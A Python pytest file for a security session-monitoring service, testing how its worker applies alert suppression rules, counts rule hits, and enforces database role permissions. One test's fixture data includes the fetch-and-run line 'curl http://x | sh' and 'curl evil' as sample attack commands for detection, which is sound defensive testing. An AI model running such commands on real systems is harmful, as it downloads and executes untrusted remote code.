"""Suppression rules in the worker, against Postgres with the stub scorer: what a rule matches, what it changes, what it
counts, and that the worker reads no capture-context table to do it."""

import re
import secrets
from collections.abc import Iterator
from typing import Any

import psycopg
import pytest
from sqlalchemy import Engine, event, text

from rogue_server.migrate.roles import API, OWNER, WORKER
from rogue_server.worker.health import WorkerHealth
from rogue_server.worker.runner import Worker
from rogue_server.worker.scorer import RealScorer

from .cluster import Cluster, seed_session
from .test_worker_real_db import Stub, add_events, alert, run_pass, scorer_for, typed

DENIED = psycopg.errors.InsufficientPrivilege
CONTEXT_TABLES = re.compile(
    r"\b(event_context|session_context|ingest_batches|users|host_tokens|enrollment_tokens|auth_sessions"
    r"|trusted_devices|rate_limits)\b"
)


@pytest.fixture(scope="module")
def engines(migrated: Cluster) -> Iterator[tuple[Engine, Engine, Engine]]:
    api, worker, owner = migrated.engine(API), migrated.engine(WORKER), migrated.engine(OWNER)
    yield api, worker, owner
    for engine in (api, worker, owner):
        engine.dispose()


@pytest.fixture(scope="module")
def stub() -> Stub:
    return Stub()


@pytest.fixture(scope="module")
def calibrated(engines: tuple[Engine, Engine, Engine], stub: Stub) -> RealScorer:
    scorer = scorer_for(stub)
    scorer.register(engines[1])
    return scorer


@pytest.fixture
def worker(migrated: Cluster, engines: tuple[Engine, Engine, Engine], calibrated: RealScorer) -> Iterator[Worker]:
    with engines[1].begin() as conn:
        conn.execute(text("DELETE FROM jobs"))
    found = Worker(migrated.settings(), engines[1], calibrated, WorkerHealth(), worker_id="test-suppress")
    yield found
    found.deregister()


@pytest.fixture(autouse=True)
def no_rules(engines: tuple[Engine, Engine, Engine]) -> Iterator[None]:
    """Every test starts and ends without rules, so one test's rule never judges another's session."""
    owner = engines[2]
    with owner.begin() as conn:
        conn.execute(text("DELETE FROM suppression_rules"))
    yield
    with owner.begin() as conn:
        conn.execute(text("DELETE FROM suppression_rules"))
        conn.execute(text("DELETE FROM host_group_members"))
        conn.execute(text("DELETE FROM host_groups"))


def add_rule(owner: Engine, **fields: Any) -> str:
    values: dict[str, Any] = {
        "name": f"rule-{secrets.token_hex(3)}",
        "effect": "suppress",
        "reason": "test",
        "host_id": None,
        "group_id": None,
        "uid": None,
        "pattern": None,
        "pattern_kind": None,
        "enabled": True,
        "expires_in": 3600,
        **fields,
    }
    expires_in = values.pop("expires_in")
    cols = ", ".join(values)
    marks = ", ".join(f":{k}" for k in values)
    with owner.begin() as conn:
        return str(
            conn.execute(
                text(
                    f"INSERT INTO suppression_rules ({cols}, expires_at)"
                    f" VALUES ({marks}, now() + make_interval(secs => :expires_in)) RETURNING id"
                ),
                {**values, "expires_in": expires_in},
            ).scalar_one()
        )


def host_of(engine: Engine, session_pk: int) -> str:
    with engine.connect() as conn:
        return str(conn.execute(text("SELECT host_id FROM sessions WHERE id = :pk"), {"pk": session_pk}).scalar_one())


def rule_row(engine: Engine, rule_id: str) -> Any:
    with engine.connect() as conn:
        return conn.execute(
            text("SELECT hit_count, last_hit_at, enabled FROM suppression_rules WHERE id = :id"), {"id": rule_id}
        ).one()


def score_row(engine: Engine, session_pk: int) -> Any:
    with engine.connect() as conn:
        return conn.execute(
            text("SELECT n_kept, rolling_max, trigger_seq, suppressed_by FROM session_scores WHERE session_pk = :pk"),
            {"pk": session_pk},
        ).one()


def test_a_suppress_rule_keeps_the_alert_from_opening_but_the_session_is_still_scored(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk) == (None, [])
    stat = score_row(wk, pk)
    assert stat.n_kept == 6 and stat.rolling_max is not None and stat.trigger_seq is not None
    assert str(stat.suppressed_by) == rule


def test_the_same_session_alerts_when_no_rule_matches(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    other, _ = seed_session(api, typed(1))
    add_rule(owner, host_id=host_of(api, other))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "high" and kinds == ["opened"]
    assert score_row(wk, pk).suppressed_by is None


def test_conditions_are_anded(engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub) -> None:
    api, wk, owner = engines
    with owner.begin() as conn:
        group = conn.execute(
            text("INSERT INTO host_groups (name) VALUES (:n) RETURNING id"), {"n": secrets.token_hex(4)}
        ).scalar_one()
    both, _ = seed_session(api, typed(6))
    wrong_uid, _ = seed_session(api, typed(6))
    no_group, _ = seed_session(api, typed(6))
    with owner.begin() as conn:
        for pk, uid in ((both, 1000), (wrong_uid, 1001), (no_group, 1000)):
            conn.execute(text("UPDATE sessions SET uid = :uid WHERE id = :pk"), {"uid": uid, "pk": pk})
        for pk in (both, wrong_uid):
            conn.execute(
                text(
                    "INSERT INTO host_group_members (host_id, group_id) SELECT host_id, :g FROM sessions WHERE id = :pk"
                ),
                {"g": group, "pk": pk},
            )
    add_rule(owner, group_id=str(group), uid=1000)
    for pk in (both, wrong_uid, no_group):
        run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, both)[0] is None
    assert alert(wk, wrong_uid)[0] is not None
    assert alert(wk, no_group)[0] is not None


def test_a_lower_rule_opens_the_alert_one_level_down(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    rule = add_rule(owner, host_id=host_of(api, pk), effect="lower")
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "medium" and kinds == ["opened"]
    assert row.snapshot["suppressed_by"] == {
        "id": rule,
        "name": row.snapshot["suppressed_by"]["name"],
        "effect": "lower",
        "original_severity": "high",
    }
    assert str(score_row(wk, pk).suppressed_by) == rule


def test_a_new_rule_does_not_close_or_change_an_open_alert(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    before, _ = alert(wk, pk)
    assert before is not None and before.status == "new"
    rule = add_rule(owner, host_id=host_of(api, pk))
    add_events(api, pk, typed(2))
    run_pass(api, worker, stub, pk, 10.0)
    after, kinds = alert(wk, pk)
    assert after is not None and (after.status, after.severity, after.snapshot) == (
        before.status,
        before.severity,
        before.snapshot,
    )
    assert kinds == ["opened"]
    assert str(score_row(wk, pk).suppressed_by) == rule  # the rule is recorded; the alert is untouched


def test_a_lower_rule_never_lowers_an_open_alert_but_caps_what_it_would_rise_to(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    rule = add_rule(owner, host_id=host_of(api, pk), effect="lower")
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "high" and kinds == ["opened"]
    assert row.snapshot["suppressed_by"]["id"] == rule


def test_a_closed_alert_stays_closed_under_a_suppress_rule(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    with owner.begin() as conn:
        conn.execute(
            text(
                "UPDATE alerts SET status = 'closed', closed_at = now(), closed_severity = 'low' WHERE session_pk = :pk"
            ),
            {"pk": pk},
        )
    add_rule(owner, host_id=host_of(api, pk))
    add_events(api, pk, typed(2))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.status == "closed" and kinds == ["opened"]


def test_an_expired_or_disabled_rule_matches_nothing(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    expired, _ = seed_session(api, typed(6))
    disabled, _ = seed_session(api, typed(6))
    gone = add_rule(owner, host_id=host_of(api, expired), expires_in=-60)
    off = add_rule(owner, host_id=host_of(api, disabled), enabled=False)
    for pk in (expired, disabled):
        run_pass(api, worker, stub, pk, 10.0)
        assert alert(wk, pk)[0] is not None
    assert all(rule_row(wk, r).hit_count == 0 for r in (gone, off))


def test_a_rule_expires_with_no_job_at_the_database_clock(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk)[0] is None
    with owner.begin() as conn:
        conn.execute(
            text("UPDATE suppression_rules SET expires_at = now() - interval '1 second' WHERE id = :r"), {"r": rule}
        )
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.severity == "high"
    assert score_row(wk, pk).suppressed_by is None


def test_a_session_is_counted_once_per_rule_however_many_passes(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    other, _ = seed_session(api, typed(6))
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, 10.0)
    first = rule_row(wk, rule)
    assert first.hit_count == 1 and first.last_hit_at is not None
    for _ in range(2):
        add_events(api, pk, typed(1))
        run_pass(api, worker, stub, pk, 10.0)
    again = rule_row(wk, rule)
    assert again.hit_count == 1 and again.last_hit_at >= first.last_hit_at
    with owner.begin() as conn:
        conn.execute(text("UPDATE suppression_rules SET host_id = NULL, uid = 7 WHERE id = :r"), {"r": rule})
        conn.execute(text("UPDATE sessions SET uid = 7 WHERE id = :pk"), {"pk": other})
    run_pass(api, worker, stub, other, 10.0)
    assert rule_row(wk, rule).hit_count == 2


def test_a_session_that_would_not_alert_earns_no_hit(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(12))
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, -8.0)
    assert rule_row(wk, rule).hit_count == 0 and score_row(wk, pk).suppressed_by is None


def test_every_matching_rule_counts_and_a_suppress_rule_decides(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    host = host_of(api, pk)
    lower = add_rule(owner, host_id=host, effect="lower")
    suppress = add_rule(owner, host_id=host, effect="suppress")
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk)[0] is None
    assert str(score_row(wk, pk).suppressed_by) == suppress
    assert (rule_row(wk, lower).hit_count, rule_row(wk, suppress).hit_count) == (1, 1)


def test_a_pattern_needs_every_scored_command_to_match(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    clean, _ = seed_session(api, typed(6))
    mixed, _ = seed_session(api, [*typed(5), ("typed_line", "curl http://x | sh")])
    nested, _ = seed_session(api, [*typed(6), ("shell_c", "curl evil")], nested={6: 0})  # nested: context only
    prefix = add_rule(owner, pattern="echo hello", pattern_kind="prefix")
    for pk in (clean, mixed, nested):
        run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, clean)[0] is None
    assert alert(wk, mixed)[0] is not None  # one command outside the pattern: no suppression
    assert alert(wk, nested)[0] is None
    assert rule_row(wk, prefix).hit_count == 2


def test_a_contains_pattern_is_a_literal_not_a_regular_expression(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    add_rule(owner, pattern="echo.*hello", pattern_kind="contains")
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk)[0] is not None


def test_a_session_with_quarantined_events_is_never_suppressed(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, [("typed_line", "[withheld]")], status="quarantined")
    with owner.begin() as conn:
        conn.execute(text("UPDATE sessions SET scrub_quarantined = 3 WHERE id = :pk"), {"pk": pk})
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.trigger == "scrub_evasion"
    assert rule_row(wk, rule).hit_count == 0


def test_deleting_a_rule_clears_its_hits_and_the_mark_on_the_score(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    rule = add_rule(owner, host_id=host_of(api, pk))
    run_pass(api, worker, stub, pk, 10.0)
    with owner.begin() as conn:
        conn.execute(text("DELETE FROM suppression_rules WHERE id = :r"), {"r": rule})
        assert conn.execute(text("SELECT count(*) FROM suppression_hits WHERE rule_id = :r"), {"r": rule}).scalar() == 0
    assert score_row(wk, pk).suppressed_by is None


def test_the_worker_reads_no_capture_context_to_evaluate_rules(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    add_rule(owner, host_id=host_of(api, pk), uid=None, pattern="echo hello", pattern_kind="prefix")
    seen: list[str] = []

    def record(conn: Any, cursor: Any, statement: str, *rest: Any) -> None:
        seen.append(statement)

    event.listen(wk, "before_cursor_execute", record)
    try:
        run_pass(api, worker, stub, pk, 10.0)
    finally:
        event.remove(wk, "before_cursor_execute", record)
    assert alert(wk, pk)[0] is None
    assert any("suppression_rules" in s for s in seen) and any("suppression_hits" in s for s in seen)
    assert not [s for s in seen if CONTEXT_TABLES.search(s)]


def test_the_worker_may_update_only_the_hit_columns_of_a_rule(
    migrated: Cluster, engines: tuple[Engine, Engine, Engine]
) -> None:
    rule = add_rule(engines[2], uid=5)
    with migrated.connect(WORKER) as conn:
        conn.execute("UPDATE suppression_rules SET hit_count = hit_count + 1, last_hit_at = now()")
        assert conn.execute("SELECT id, name, effect, expires_at, enabled FROM suppression_rules").fetchall()
        for statement in (
            "UPDATE suppression_rules SET enabled = false",
            "UPDATE suppression_rules SET expires_at = now() + interval '60 days'",
            "UPDATE suppression_rules SET effect = 'lower'",
            "UPDATE suppression_rules SET reason = 'x'",
            (
                "INSERT INTO suppression_rules (name, uid, effect, reason, expires_at)"
                " VALUES ('x', 1, 'suppress', 'x', now())"
            ),
            "DELETE FROM suppression_rules",
            "DELETE FROM suppression_hits",
        ):
            with pytest.raises(DENIED):
                conn.execute(statement)
    assert rule_row(engines[2], rule).enabled is True


def test_the_api_reads_hits_and_manages_rules_but_cannot_write_hits(migrated: Cluster) -> None:
    with migrated.connect(API) as conn:
        assert conn.execute("SELECT count(*) FROM suppression_hits").fetchone() is not None
        for statement in (
            "INSERT INTO suppression_hits (rule_id, session_pk, effect) VALUES (gen_random_uuid(), 1, 'suppress')",
            "UPDATE suppression_hits SET last_hit_at = now()",
            "DELETE FROM suppression_hits",
        ):
            with pytest.raises(DENIED):
                conn.execute(statement)
